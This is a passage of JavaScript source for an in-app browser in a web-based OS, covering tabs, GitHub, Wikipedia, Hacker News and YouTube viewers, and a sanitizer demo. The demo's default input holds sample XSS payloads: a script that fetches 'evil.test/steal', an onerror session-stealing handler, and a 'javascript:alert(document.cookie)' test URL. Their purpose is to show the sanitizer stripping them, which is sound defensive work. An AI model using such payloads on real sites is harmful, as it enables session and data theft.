      tab.content = { kind: 'youtube_portal', url, activeVideo: null, activeCat: qParam ? '' : 'featured', query: qParam, videos };
      renderBrowserWindow();
      return;
    }

    // GitHub native API viewer (works cleanly despite GitHub X-Frame-Options: DENY!)
    if (uObj && uObj.hostname === 'github.com') {
      const segs = uObj.pathname.split('/').filter(Boolean);
      if (segs.length >= 2) {
        const owner = segs[0], repo = segs[1];
        const isBlob = segs[2] === 'blob' && segs.length >= 5;
        const isTree = segs[2] === 'tree' && segs.length >= 4;
        const branch = (isBlob || isTree) ? segs[3] : '';
        const subPath = (isBlob || isTree) ? segs.slice(4).join('/') : '';
        tab.mode = 'shield';
        try {
          if (isBlob) {
            const rawResp = await fetch('https://api.github.com/repos/' + owner + '/' + repo + '/contents/' + subPath + (branch ? ('?ref=' + encodeURIComponent(branch)) : ''), { headers: { Accept: 'application/vnd.github.raw+json' } });
            if (!rawResp.ok) throw new Error('GitHub HTTP ' + rawResp.status);
            const code = (await rawResp.text()).slice(0, 48000);
            tab.loading = false;
            tab.icon = '🐙';
            tab.title = subPath.split('/').pop() + ' · ' + repo;
            tab.shieldStat = { blocked: false, text: '🐙 GitHub File · 0 scripts · ' + policy.execUs + ' us' };
            tab.content = { kind: 'github_file', owner, repo, branch: branch || 'main', path: subPath, code, url };
            renderBrowserWindow();
            return;
          }
          const [meta, entries, rd] = await Promise.all([
            fetch('https://api.github.com/repos/' + owner + '/' + repo).then(r => r.ok ? r.json() : null),
            fetch('https://api.github.com/repos/' + owner + '/' + repo + '/contents/' + subPath + (branch ? ('?ref=' + encodeURIComponent(branch)) : '')).then(r => r.ok ? r.json() : []),
            subPath ? Promise.resolve('') : fetch('https://api.github.com/repos/' + owner + '/' + repo + '/readme', { headers: { Accept: 'application/vnd.github.raw+json' } }).then(r => r.ok ? r.text() : ''),
          ]);
          const defBranch = (meta && meta.default_branch) || branch || 'main';
          const list = Array.isArray(entries) ? entries.slice().sort((a, b) => (a.type === b.type ? a.name.localeCompare(b.name) : a.type === 'dir' ? -1 : 1)) : [];
          tab.loading = false;
          tab.icon = '🐙';
          tab.title = owner + '/' + repo + (subPath ? '/' + subPath : '');
          tab.shieldStat = { blocked: false, text: '🐙 GitHub Native Viewer · 0 scripts · ' + policy.execUs + ' us' };
          tab.content = { kind: 'github_repo', owner, repo, branch: defBranch, subPath, meta, entries: list, readme: (rd || '').slice(0, 24000), url };
          renderBrowserWindow();
          return;
        } catch (e) {
          tab.loading = false;
          tab.icon = '🐙';
          tab.title = owner + '/' + repo;
          tab.content = { kind: 'error', title: 'GitHub API limit or network error', message: e.message, fallbackUrl: url };
          renderBrowserWindow();
          return;
        }
      }
    }

    if (tab.mode === 'live') {
      tab.loading = false;
      tab.icon = '🌐';
      try { tab.title = uObj ? (uObj.hostname.includes('wikipedia') ? decodeURIComponent(uObj.pathname.replace(/^\/wiki\//, '')).replace(/_/g, ' ') : uObj.hostname) : url; } catch { tab.title = url; }
      tab.shieldStat = { blocked: false, text: '🌐 Live Frame · URL verified (' + policy.execUs + ' us)' };
      tab.content = { kind: 'live_iframe', url, externalUrl: url };
      renderBrowserWindow();
      return;
    }

    try {
      if (!uObj) throw new Error('Invalid URL');
      if (uObj.hostname === 'news.ycombinator.com') {
        const ids = await fetch('https://hacker-news.firebaseio.com/v0/topstories.json').then(r => r.json());
        const top = (Array.isArray(ids) ? ids.slice(0, 14) : []);
        const stories = await Promise.all(top.map(id => fetch('https://hacker-news.firebaseio.com/v0/item/' + id + '.json').then(r => r.json()).catch(() => null)));
        const items = stories.filter(Boolean).map(s => ({
          badge: '', tag: (s.score || 0) + ' PTS',
          title: s.title || '(untitled)',
          desc: 'by ' + (s.by || 'anon') + ' · ' + (s.descendants || 0) + ' comments',
          url: s.url || ('https://news.ycombinator.com/item?id=' + s.id),
        }));
        tab.loading = false;
        tab.icon = '📰';
        tab.title = 'Hacker News';
        tab.shieldStat = { blocked: false, text: '🛡 HN Live Feed · 0 scripts · ' + policy.execUs + ' us' };
        tab.content = { kind: 'feed', heading: 'Hacker News — Top Stories', sourceUrl: url, items };
        renderBrowserWindow();
        return;
      }
      const wikiM = uObj.hostname.match(/^([a-z-]+)\.wikipedia\.org$/i);
      if (wikiM && uObj.pathname.startsWith('/wiki/')) {
        const lang = wikiM[1], slug = uObj.pathname.slice('/wiki/'.length);
        const restUrl = 'https://' + lang + '.wikipedia.org/api/rest_v1/page/mobile-html/' + slug;
        let html = '';
        try {
          const r = await fetch(restUrl);
          if (r.ok) html = await r.text();
        } catch {}
        if (!html) {
          const sum = await fetch('https://' + lang + '.wikipedia.org/api/rest_v1/page/summary/' + slug).then(r => r.json());
          html = '<title>' + (sum.title || slug) + '</title><h1>' + (sum.title || slug) + '</h1><p>' + (sum.extract || '') + '</p>';
        }
        const res = shield.sanitizeHtml(html);
        tab.loading = false;
        tab.icon = '📖';
        tab.title = res.title || decodeURIComponent(slug).replace(/_/g, ' ');
        tab.shieldStat = { blocked: false, text: '🛡 ' + res.scriptsStripped + ' scr / ' + res.embedsStripped + ' emb stripped · ' + res.execUs + ' us' };
        tab.content = { kind: 'reader', url, title: tab.title, text: cleanShieldMarkdown(res.cleanText), stats: res };
        renderBrowserWindow();
        return;
      }
      const r = await fetch(url);
      if (!r.ok) throw new Error('HTTP ' + r.status);
      const rawHtml = await r.text();
      const res = shield.sanitizeHtml(rawHtml);
      tab.loading = false;
      tab.icon = '🛡';
      tab.title = res.title || uObj.hostname;
      tab.shieldStat = { blocked: false, text: '🛡 ' + res.scriptsStripped + ' scr / ' + res.handlersStripped + ' hnd stripped · ' + res.execUs + ' us' };
      tab.content = { kind: 'reader', url, title: tab.title, text: cleanShieldMarkdown(res.cleanText), stats: res };
      renderBrowserWindow();
    } catch (e) {
      tab.loading = false;
      tab.icon = '🌐';
      tab.title = url;
      tab.shieldStat = { blocked: false, text: '🛡 CORS restricted — use Live or ↗' };
      tab.content = { kind: 'cors_fallback', url, reason: e.message };
      renderBrowserWindow();
    }
  }

  function renderBrowserChrome() {
    const tabbar = $('br-tabbar');
    const tab = activeBrowserTab();
    if (tabbar) {
      const nodes = browserTabs.map(t => {
        const b = document.createElement('div');
        b.className = 'br-tab' + (t.id === activeBrowserTabId ? ' on' : '');
        const ic = document.createElement('span'); ic.textContent = t.loading ? '⏳' : t.icon;
        const tt = document.createElement('span'); tt.className = 'br-tab-t'; tt.textContent = t.title;
        const xb = document.createElement('button'); xb.type = 'button'; xb.className = 'br-tab-x'; xb.textContent = '×';
        xb.title = 'Close tab';
        xb.onclick = ev => {
          ev.stopPropagation();
          browserTabs = browserTabs.filter(x => x.id !== t.id);
          if (!browserTabs.length) {
            const nt = createBrowserTab('jot://home');
            navigateBrowserTab(nt, 'jot://home', true);
          } else if (activeBrowserTabId === t.id) {
            activeBrowserTabId = browserTabs[browserTabs.length - 1].id;
            renderBrowserWindow();
          } else {
            renderBrowserChrome();
          }
        };
        b.onclick = () => { activeBrowserTabId = t.id; renderBrowserWindow(); };
        b.append(ic, tt, xb);
        return b;
      });
      const addB = document.createElement('button');
      addB.type = 'button'; addB.className = 'br-tab-add'; addB.textContent = '+'; addB.title = 'New Tab';
      addB.onclick = () => {
        const nt = createBrowserTab('jot://home');
        navigateBrowserTab(nt, 'jot://home', true);
      };
      tabbar.replaceChildren(...nodes, addB);
    }
    if (!tab) return;
    if ($('br-url')) $('br-url').value = tab.url;
    if ($('br-back')) $('br-back').disabled = tab.histIdx <= 0;
    if ($('br-fwd')) $('br-fwd').disabled = tab.histIdx >= tab.history.length - 1;
    if ($('br-mode-shield')) $('br-mode-shield').classList.toggle('on', tab.mode === 'shield');
    if ($('br-mode-live')) $('br-mode-live').classList.toggle('on', tab.mode === 'live');
    const bmBtn = $('br-bm-add');
    if (bmBtn) bmBtn.classList.toggle('on', browserBookmarks.some(b => b.url === tab.url));
    const pill = $('br-shield-pill');
    if (pill) {
      pill.textContent = (tab.shieldStat && tab.shieldStat.text) || '🛡 Wasm Shield Ready';
      pill.classList.toggle('bad', !!(tab.shieldStat && tab.shieldStat.blocked));
    }
    const bmBar = $('br-bmarks');
    if (bmBar) {
      bmBar.replaceChildren(...browserBookmarks.map(bm => {
        const b = document.createElement('button');
        b.type = 'button'; b.className = 'br-bm';
        b.textContent = bm.title;
        b.title = bm.url;
        b.onclick = () => navigateBrowserTab(activeBrowserTab(), bm.url, true, bm.mode || '');
        return b;
      }));
    }
  }

  function renderBrowserWindow() {
    renderBrowserChrome();
    const view = $('br-view');
    const tab = activeBrowserTab();
    if (!view || !tab) return;
    const c = tab.content || { kind: 'home' };

    if (c.kind === 'home') {
      const page = document.createElement('div');
      page.className = 'br-page';
      const hero = document.createElement('div');
      hero.className = 'br-hero';
      hero.innerHTML =
        '<div class="br-hero-title">🌐 jot Browser</div>' +
        '<div class="br-hero-sub">Every URL and reader page is screened by a formally verified pure-Wasm shield (<code>jot_browser_shield.wasm</code> · 0 scripts · 0 alloc · O(N) WCET).</div>';
      const sf = document.createElement('form');
      sf.className = 'br-search-box';
      sf.innerHTML = '<input type="text" placeholder="' + (getSettings().lang === 'ja' ? 'URL を入力、またはキーワード検索（日本語 / English）…' : 'Enter a URL or search keywords (English / 日本語)…') + '"><button type="submit" class="primary xs">Go</button>';
      sf.onsubmit = ev => { ev.preventDefault(); const v = sf.querySelector('input').value.trim(); if (v) navigateBrowserTab(tab, v, true); };
      hero.appendChild(sf);
      page.appendChild(hero);

      const dials = [
        ['📖 Wikipedia (WebAssembly)', 'Live Interactive View', getSettings().lang === 'ja' ? 'https://ja.wikipedia.org/wiki/WebAssembly' : 'https://en.wikipedia.org/wiki/WebAssembly', 'live'],
        ['▶ YouTube Player', 'Watch YouTube inside jot OS', 'https://www.youtube.com', 'shield'],
        ['🐙 GitHub: WebAssembly/spec', 'Native Repo, Files & README', 'https://github.com/WebAssembly/spec', 'shield'],
        ['📰 Hacker News Live', 'Zero-Script Top Stories', 'https://news.ycombinator.com', 'shield'],
        ['🗺 OpenStreetMap Live', 'Sandboxed Interactive Map', 'https://www.openstreetmap.org/export/embed.html?bbox=139.68%2C35.65%2C139.79%2C35.72&layer=mapnik', 'live'],
        ['🛡 Wasm Shield Lab', 'Live XSS & Script Neutralizer', 'jot://shield', 'shield'],
        ['📄 Local /home/demo.html', 'Preview Local VFS HTML', 'jot://getVfs()/home/Documents/demo.html', 'shield'],
      ];
      const grid = document.createElement('div');
      grid.className = 'br-dial';
      for (const [title, sub, u, m] of dials) {
        const card = document.createElement('button');
        card.type = 'button'; card.className = 'br-card';
        card.innerHTML = '<b></b><span></span>';
        card.querySelector('b').textContent = title;
        card.querySelector('span').textContent = sub;
        card.onclick = () => navigateBrowserTab(tab, u, true, m);
        grid.appendChild(card);
      }
      page.appendChild(grid);
      view.replaceChildren(page);
      return;
    }

    if (c.kind === 'shield_lab') {
      const page = document.createElement('div');
      page.className = 'br-page';
      const defaultPayload =
        '<title>Untrusted Promo Page</title>\n' +
        '<h1>Special Offer</h1>\n' +
        '<script>alert("XSS attack!"); fetch("https://evil.test/steal");</script>\n' +
        '<iframe src="https://ads.doubleclick.net/track"></iframe>\n' +
        '<p>Hello &amp; welcome to <b>jot Browser</b>!</p>\n' +
        '<img src="x" onerror="stealSession()">\n' +
        '<ul><li>Scripts &amp; iframes stripped in Wasm</li><li>Zero heap allocation, formally verified</li></ul>';
      page.innerHTML =
        '<div class="hub-head"><div><b>🛡 Live Wasm Web Shield Lab (<code>jot_browser_shield.wasm</code>)</b><p class="dim xs-note">Paste any untrusted HTML or XSS payload below and run the 4-verified pure-Wasm sanitizer in real time.</p></div><div class="wasm-foot-btns"><button type="button" class="xs" id="br-lab-badurl">Test javascript: URL</button><button type="button" class="primary xs" id="br-lab-run">▶ Run Wasm Shield</button></div></div>' +
        '<textarea id="br-lab-in" class="br-lab-ta" spellcheck="false"></textarea>' +
        '<div id="br-lab-kpis" class="br-lab-kpis"></div>' +
        '<div id="br-lab-out" class="br-article"></div>';
      const ta = page.querySelector('#br-lab-in');
      ta.value = defaultPayload;
      const runLab = async () => {
        const sh = await ensureWebShield();
        const r = sh.sanitizeHtml(ta.value);
        const kpis = page.querySelector('#br-lab-kpis');
        const rows = [
          ['EXEC TIME', r.execUs + ' us'],
          ['SCRIPTS STRIPPED', String(r.scriptsStripped)],
          ['EMBEDS STRIPPED', String(r.embedsStripped)],
          ['HANDLERS / TRACKERS', String(r.handlersStripped)],
          ['TAGS PARSED', String(r.tagsSeen)],
          ['SIZE REDUCTION', r.bytesIn + ' → ' + r.bytesOut + ' B'],
        ];
        kpis.replaceChildren(...rows.map(([k, v]) => {
          const d = document.createElement('div');
          d.innerHTML = '<dt></dt><dd></dd>';
          d.querySelector('dt').textContent = k;
          d.querySelector('dd').textContent = v;
          return d;
        }));
        const out = page.querySelector('#br-lab-out');
        out.replaceChildren(renderSafeMarkdown((r.title ? '# ' + r.title + '\n\n' : '') + r.cleanText));
        tab.shieldStat = { blocked: false, text: '🛡 ' + r.scriptsStripped + ' scr / ' + r.embedsStripped + ' emb / ' + r.handlersStripped + ' hnd · ' + r.execUs + ' us' };
        renderBrowserChrome();
      };
      page.querySelector('#br-lab-run').onclick = runLab;
      page.querySelector('#br-lab-badurl').onclick = () => navigateBrowserTab(tab, 'javascript:alert(document.cookie)', true);
      view.replaceChildren(page);
      runLab();
      return;
    }

    if (c.kind === 'blocked') {
      const box = document.createElement('div');
      box.className = 'br-blocked';
      box.innerHTML = '<h2>🛑 Navigation Blocked by jot_browser_shield.wasm</h2><p></p><div class="dim xs-note"></div><div class="wasm-foot-btns"><button type="button" class="primary xs" id="br-blk-home">Return to Start Page</button></div>';
      box.querySelector('p').textContent = c.policy.reason;
      box.querySelector('.xs-note').textContent = 'Blocked URL: ' + c.url + ' · Verdict: ' + c.policy.kind + ' (' + c.policy.execUs + ' us · JOT-WASM-CERT/1)';
      box.querySelector('#br-blk-home').onclick = () => navigateBrowserTab(tab, 'jot://home', true);
      view.replaceChildren(box);
      return;
    }

    if (c.kind === 'live_iframe' || c.kind === 'local_live') {
      const bar = document.createElement('div');
      bar.className = 'br-live-bar';
      bar.innerHTML = '<span>🌐 Live Sandboxed View (URL verified by Wasm)</span><div class="wasm-foot-btns"><button type="button" class="xs" id="br-to-shield">🛡 Shield Reader</button><a class="os-btn-link xs" id="br-ext-a" target="_blank" rel="noopener noreferrer">↗ Open External</a></div>';
      bar.querySelector('#br-to-shield').onclick = () => navigateBrowserTab(tab, c.externalUrl || c.url, false, 'shield');
      const a = bar.querySelector('#br-ext-a');
      if (c.kind === 'live_iframe') a.href = c.externalUrl || c.url; else a.hidden = true;
      const ifr = document.createElement('iframe');
      ifr.className = 'br-iframe';
      ifr.setAttribute('sandbox', 'allow-scripts allow-same-origin allow-forms allow-popups allow-presentation');
      ifr.setAttribute('allow', 'accelerometer; autoplay; clipboard-write; encrypted-media; gyroscope; picture-in-picture; fullscreen');
      ifr.setAttribute('referrerpolicy', 'strict-origin-when-cross-origin');
      if (c.kind === 'local_live') ifr.srcdoc = c.rawHtml || '';
      else ifr.src = c.url;
      view.replaceChildren(bar, ifr);
      return;
    }

    if (c.kind === 'youtube_portal') {
      const page = document.createElement('div');
      page.className = 'br-page';

      // Top YouTube bar (search keywords OR paste any YouTube URL/ID + optional API key)
      const top = document.createElement('div');
      top.className = 'br-yt-box';
      top.innerHTML =
        '<div class="br-yt-bar">' +
          '<span class="br-yt-brand">▶ YouTube</span>' +
          '<form class="br-search-box" id="br-yt-form"><input id="br-yt-in" type="text" placeholder="' + (getSettings().lang === 'ja' ? '日本語・英語で動画を検索（例: マリオ, ピアノ, game engine）または URL / Video ID…' : 'Search YouTube videos (e.g. synthwave, game engine, wasm) or paste a URL / Video ID…') + '"><button type="submit" class="primary xs">Search / Play</button></form>' +
          '<button type="button" class="ghost xs" id="br-yt-key-btn" title="Optional YouTube Data API v3 key for full search">🔑 API Key</button>' +
          '<a class="xs" href="https://www.youtube.com" target="_blank" rel="noopener noreferrer">↗ YouTube.com</a>' +
        '</div>' +
        '<div class="br-yt-keybox" id="br-yt-keybox" hidden>' +
          '<span class="dim xs-note">Optional YouTube Data API v3 key (sessionStorage only):</span>' +
          '<input id="br-yt-key-in" type="password" placeholder="AIza…">' +
          '<button type="button" class="primary xs" id="br-yt-key-save">Save</button>' +
          '<button type="button" class="ghost xs" id="br-yt-key-clr">Clear</button>' +
        '</div>' +
        '<div class="br-yt-tabs" id="br-yt-tabs"></div>';
      const ytIn = top.querySelector('#br-yt-in');
      ytIn.value = c.query || '';
      const keyBox = top.querySelector('#br-yt-keybox');
      top.querySelector('#br-yt-key-btn').onclick = () => { keyBox.hidden = !keyBox.hidden; };
      top.querySelector('#br-yt-key-save').onclick = () => {
        const k = top.querySelector('#br-yt-key-in').value.trim();
        try { if (k) sessionStorage.setItem('jot_os_yt_api_key', k); } catch {}
        keyBox.hidden = true;
        notify('Saved YouTube API key (session only)', 'ok');
      };
      top.querySelector('#br-yt-key-clr').onclick = () => {
        try { sessionStorage.removeItem('jot_os_yt_api_key'); } catch {}
        top.querySelector('#br-yt-key-in').value = '';
        keyBox.hidden = true;
        notify('Cleared YouTube API key', '');
      };
      const playVideoInHub = async (vid, fallbackTitle = '', fallbackAuthor = '', startSec = 0) => {
        const vObj = { id: vid, title: fallbackTitle || ('YouTube · ' + vid), author: fallbackAuthor || 'YouTube', startSec };
        c.activeVideo = vObj;
        tab.title = vObj.title;
        tab.url = 'https://www.youtube.com/watch?v=' + vid + (startSec > 0 ? ('&t=' + startSec + 's') : '');
        tab.shieldStat = { blocked: false, text: '▶ Playing ' + vid + ' · URL verified' };
        recordYtHistory(vObj);
        renderBrowserWindow();
        const meta = await resolveYouTubeMeta(vid);
        if (meta && c.activeVideo && c.activeVideo.id === vid) {
          c.activeVideo.title = meta.title;
          c.activeVideo.author = meta.author;
          tab.title = meta.title;
          recordYtHistory(c.activeVideo);
          const tEl = view.querySelector('#br-yt-now-title');
          const aEl = view.querySelector('#br-yt-now-author');
          if (tEl) tEl.textContent = meta.title;
          if (aEl) aEl.textContent = meta.author;
          renderBrowserChrome();
        }
      };

      top.querySelector('#br-yt-form').onsubmit = async ev => {
        ev.preventDefault();
        const raw = ytIn.value.trim();
        if (!raw) return;
        const directId = extractYouTubeId(raw) || (/^[a-zA-Z0-9_-]{11}$/.test(raw) ? raw : '');
        if (directId) {
          playVideoInHub(directId, '', '', extractYouTubeStartSec(raw));
          return;
        }
        c.query = raw;
        c.activeCat = '';
        tab.loading = true;
        renderBrowserChrome();
        c.videos = await searchYouTubeVideos(raw);
        tab.loading = false;
        tab.title = 'YouTube: ' + raw;
        tab.shieldStat = { blocked: false, text: '▶ YouTube · ' + c.videos.length + ' videos · 0 scripts' };
        renderBrowserWindow();
      };

      const tabsEl = top.querySelector('#br-yt-tabs');
      tabsEl.replaceChildren(...YT_CATEGORIES.map(cat => {
        const b = document.createElement('button');
        b.type = 'button';
        b.className = 'br-yt-tab' + (c.activeCat === cat.id ? ' on' : '');
        b.textContent = cat.label;
        b.onclick = async () => {
          c.activeCat = cat.id;
          c.query = '';
          if (cat.id === 'history') { c.videos = ytHistory.slice(); renderBrowserWindow(); return; }
          if (cat.id === 'saved') { c.videos = ytSaved.slice(); renderBrowserWindow(); return; }
          tab.loading = true; renderBrowserChrome();
          c.videos = await searchYouTubeVideos(cat.q);
          tab.loading = false;
          tab.shieldStat = { blocked: false, text: '▶ YouTube · ' + cat.label + ' (' + c.videos.length + ')' };
          renderBrowserWindow();
        };
        return b;
      }));
      page.appendChild(top);

      // Active Inline Widescreen Player Stage
      if (c.activeVideo && c.activeVideo.id) {
        const v = c.activeVideo;
        const stage = document.createElement('div');
        stage.className = 'br-yt-stage';
        const ifr = document.createElement('iframe');
        ifr.className = 'br-yt-player';
        ifr.src = 'https://www.youtube-nocookie.com/embed/' + encodeURIComponent(v.id) + '?rel=0' + (v.startSec > 0 ? ('&start=' + v.startSec) : '');
        ifr.setAttribute('sandbox', 'allow-scripts allow-same-origin allow-forms allow-popups allow-presentation');
        ifr.setAttribute('allow', 'accelerometer; autoplay; clipboard-write; encrypted-media; gyroscope; picture-in-picture; fullscreen');
        ifr.setAttribute('allowfullscreen', '');
        ifr.setAttribute('referrerpolicy', 'strict-origin-when-cross-origin');
        const metaBar = document.createElement('div');
        metaBar.className = 'br-yt-meta';
        const isSaved = ytSaved.some(s => s.id === v.id);
        metaBar.innerHTML =
          '<div><b id="br-yt-now-title"></b><div class="dim xs-note" id="br-yt-now-author"></div></div>' +
          '<div class="wasm-foot-btns">' +
            '<button type="button" class="xs" id="br-yt-save-btn"></button>' +
            '<a class="xs" target="_blank" rel="noopener noreferrer" id="br-yt-watch-ext">↗ Watch on YouTube</a>' +
          '</div>';
        metaBar.querySelector('#br-yt-now-title').textContent = v.title;
        metaBar.querySelector('#br-yt-now-author').textContent = v.author || 'YouTube';
        metaBar.querySelector('#br-yt-watch-ext').href = 'https://www.youtube.com/watch?v=' + encodeURIComponent(v.id);
        const sb = metaBar.querySelector('#br-yt-save-btn');
        sb.textContent = isSaved ? '★ Saved' : '☆ Save';
        sb.onclick = () => {
          const idx = ytSaved.findIndex(s => s.id === v.id);
          if (idx >= 0) { ytSaved.splice(idx, 1); notify('Removed from Saved Videos', ''); }
          else { ytSaved.unshift({ id: v.id, title: v.title, author: v.author || 'YouTube' }); notify('★ Saved video to Vault', 'ok'); }
          if (getLastVaultInfo().verified) saveVault(true).catch(() => {});
          renderBrowserWindow();
        };
        stage.append(ifr, metaBar);
        page.appendChild(stage);
      }

      // 16:9 Thumbnail Grid
      const grid = document.createElement('div');
      grid.className = 'br-yt-grid';
      const vids = Array.isArray(c.videos) ? c.videos : [];
      for (const v of vids) {
        const card = document.createElement('button');
        card.type = 'button';
        card.className = 'br-yt-card' + (c.activeVideo && c.activeVideo.id === v.id ? ' playing' : '');
        card.innerHTML =
          '<div class="br-yt-thumb-wrap"><img class="br-yt-thumb" loading="lazy" alt=""><span class="br-yt-play-badge"></span></div>' +
          '<div class="br-yt-info"><div class="br-yt-title"></div><div class="br-yt-sub"></div></div>';
        const img = card.querySelector('.br-yt-thumb');
        img.src = 'https://i.ytimg.com/vi/' + encodeURIComponent(v.id) + '/hqdefault.jpg';
        img.alt = v.title || '';
        card.querySelector('.br-yt-play-badge').textContent = v.duration ? ('▶ ' + v.duration) : '▶ Play';
        card.querySelector('.br-yt-title').textContent = v.title || ('YouTube · ' + v.id);
        card.querySelector('.br-yt-sub').textContent = v.author || 'YouTube';
        card.onclick = () => playVideoInHub(v.id, v.title, v.author, 0);
        grid.appendChild(card);
      }
      if (!vids.length) {
        const empty = document.createElement('p');
        empty.className = 'dim xs-note';
        empty.textContent = c.activeCat === 'history' ? 'No watch history yet — click any video or paste a YouTube URL above.'
          : c.activeCat === 'saved' ? 'No saved videos yet — click "☆ Save" while watching a video.'
          : 'No videos found for this query. Try another keyword, paste a YouTube URL, or add an optional YouTube API key.';
        page.appendChild(empty);
      } else {
        page.appendChild(grid);
      }
      view.replaceChildren(page);
      return;
    }

    if (c.kind === 'github_repo') {
      const page = document.createElement('div');
      page.className = 'br-page';
      const hd = document.createElement('div');
      hd.className = 'br-gh-head';
      const m = c.meta || {};
      hd.innerHTML =
        '<div class="br-gh-title"><b>🐙 ' + c.owner + '/' + c.repo + (c.subPath ? (' / ' + c.subPath) : '') + '</b><div class="wasm-foot-btns">' +
          (c.subPath ? '<button type="button" class="xs" id="br-gh-up">↑ Up</button>' : '') +
          '<a class="xs" target="_blank" rel="noopener noreferrer" id="br-gh-ext">↗ Open on GitHub</a>' +
        '</div></div>' +
        '<div class="dim xs-note"></div>' +
        '<div class="br-gh-stats"></div>';
      hd.querySelector('#br-gh-ext').href = c.url;
      if (c.subPath && hd.querySelector('#br-gh-up')) {
        const upPath = c.subPath.split('/').slice(0, -1).join('/');
        hd.querySelector('#br-gh-up').onclick = () => navigateBrowserTab(tab, upPath ? ('https://github.com/' + c.owner + '/' + c.repo + '/tree/' + c.branch + '/' + upPath) : ('https://github.com/' + c.owner + '/' + c.repo), true, 'shield');
      }
      hd.querySelector('.xs-note').textContent = m.description || (c.meta ? 'Repository files & README via GitHub API (zero scripts)' : 'Private repository or API rate-limited — click "↗ Open on GitHub" to view signed in.');
      hd.querySelector('.br-gh-stats').textContent = c.meta
        ? ('★ ' + (m.stargazers_count || 0) + ' stars · ⑂ ' + (m.forks_count || 0) + ' forks · ' + (m.language || 'Code') + ' · branch: ' + c.branch)
        : 'Public GitHub API returned 404/403 (private repo or unauthenticated limit)';
      page.appendChild(hd);

      if (c.entries && c.entries.length) {
        const tree = document.createElement('div');
        tree.className = 'br-gh-tree';
        for (const e of c.entries.slice(0, 60)) {
          const row = document.createElement('button');
          row.type = 'button'; row.className = 'br-gh-row';
          const left = document.createElement('span');
          left.textContent = (e.type === 'dir' ? '📁 ' : '📄 ') + e.name;
          const right = document.createElement('span');
          right.className = 'dim';
          right.textContent = e.type === 'dir' ? 'dir' : ((e.size || 0) + ' B');
          row.append(left, right);
          row.onclick = () => {
            const kindSeg = e.type === 'dir' ? 'tree' : 'blob';
            navigateBrowserTab(tab, 'https://github.com/' + c.owner + '/' + c.repo + '/' + kindSeg + '/' + c.branch + '/' + e.path, true, 'shield');
          };
          tree.appendChild(row);
        }
        page.appendChild(tree);
      }
      if (c.readme) {
        const art = document.createElement('article');
        art.className = 'br-article';
        art.replaceChildren(renderSafeMarkdown(c.readme, {
          baseRawUrl: 'https://raw.githubusercontent.com/' + c.owner + '/' + c.repo + '/' + c.branch + '/',
          baseLinkUrl: 'https://github.com/' + c.owner + '/' + c.repo + '/blob/' + c.branch + '/',
          onLink: href => navigateBrowserTab(tab, href, true),
        }));
        page.appendChild(art);
      }
      view.replaceChildren(page);
      return;
    }

    if (c.kind === 'github_file') {
      const page = document.createElement('div');
      page.className = 'br-page';
      const strip = document.createElement('div');
      strip.className = 'br-meta-strip';
      strip.innerHTML = '<span></span><div class="wasm-foot-btns"><button type="button" class="xs" id="br-gh-back">← Repo Root</button><a class="xs" id="br-gh-fext" target="_blank" rel="noopener noreferrer">↗ GitHub</a></div>';
      strip.querySelector('span').textContent = '🐙 ' + c.owner + '/' + c.repo + ' · ' + c.path + ' (' + c.code.length + ' B)';
      strip.querySelector('#br-gh-back').onclick = () => navigateBrowserTab(tab, 'https://github.com/' + c.owner + '/' + c.repo, true, 'shield');
      strip.querySelector('#br-gh-fext').href = c.url;
      const pre = document.createElement('pre');
      pre.className = 'br-gh-code';
      pre.textContent = c.code;
      page.append(strip, pre);
      view.replaceChildren(page);
      return;
    }

    if (c.kind === 'search' || c.kind === 'feed') {
      const page = document.createElement('div');
      page.className = 'br-page';
      const head = document.createElement('div');
      head.className = 'br-meta-strip';
      if (c.kind === 'search') {
        head.innerHTML = '<span></span><div class="br-search-ext"><button type="button" class="primary xs" id="br-in-yt">▶ Search in YouTube Hub</button><a class="xs" id="br-ext-gg" target="_blank" rel="noopener noreferrer">🔍 Google ↗</a><a class="xs" id="br-ext-ddg" target="_blank" rel="noopener noreferrer">🦆 DuckDuckGo ↗</a></div>';
        head.querySelector('span').textContent = '🔍 "' + c.query + '" · ' + c.items.length + ' results · 0 scripts';
        head.querySelector('#br-in-yt').onclick = () => navigateBrowserTab(tab, 'https://www.youtube.com/results?search_query=' + encodeURIComponent(c.query), true, 'shield');
        head.querySelector('#br-ext-gg').href = 'https://www.google.com/search?q=' + encodeURIComponent(c.query);
        head.querySelector('#br-ext-ddg').href = 'https://duckduckgo.com/?q=' + encodeURIComponent(c.query);
      } else {
        head.textContent = '📰 ' + c.heading + ' · ' + c.items.length + ' items · 0 scripts';
      }
      page.appendChild(head);
      const list = document.createElement('div');
      list.className = 'br-link-list';
      for (const item of c.items) {
        const row = document.createElement('button');
        row.type = 'button'; row.className = 'br-sr-card';
        row.innerHTML = '<div class="br-sr-top"><span class="br-badge"></span><span class="br-sr-dom"></span><span class="br-sr-score"></span></div><div class="br-sr-title"></div><div class="br-sr-snip"></div>';
        const bd = row.querySelector('.br-badge');
        if (item.badge) bd.classList.add(item.badge);
        bd.textContent = item.tag || 'WEB';
        row.querySelector('.br-sr-dom').textContent = item.domain || item.url;
        if (typeof item.score === 'number') row.querySelector('.br-sr-score').textContent = 'BM25 ' + item.score.toFixed(1);
        row.querySelector('.br-sr-title').textContent = item.title;
        if (c.kind === 'search') renderHighlightedSnippet(row.querySelector('.br-sr-snip'), item.desc || '', c.query);
        else row.querySelector('.br-sr-snip').textContent = item.desc || '';
        row.onclick = () => {
          if (item.extOnly) { window.open(item.url, '_blank', 'noopener,noreferrer'); return; }
          navigateBrowserTab(tab, item.url, true, item.mode || '');
        };
        list.appendChild(row);
      }
      if (!c.items.length) {
        const p = document.createElement('p'); p.className = 'dim'; p.textContent = 'No instant results found. Use the Google / YouTube buttons above.';
        list.appendChild(p);
      }
      page.appendChild(list);
      view.replaceChildren(page);
      return;
    }

    if (c.kind === 'reader') {
      const page = document.createElement('div');
      page.className = 'br-page';
      const st = c.stats || {};
      const strip = document.createElement('div');
      strip.className = 'br-meta-strip';
      strip.innerHTML = '<span></span><div class="wasm-foot-btns"><button type="button" class="xs" id="br-rd-live">🌐 Try Live View</button><a class="xs" id="br-rd-ext" target="_blank" rel="noopener noreferrer">↗ Host Tab</a></div>';
      strip.querySelector('span').textContent = '🛡 Wasm Shield Verified · ' + (st.scriptsStripped || 0) + ' scripts · ' + (st.embedsStripped || 0) + ' embeds · ' + (st.handlersStripped || 0) + ' handlers stripped · ' + (st.execUs || 1) + ' us';
      strip.querySelector('#br-rd-live').onclick = () => navigateBrowserTab(tab, c.url, false, 'live');
      const ea = strip.querySelector('#br-rd-ext');
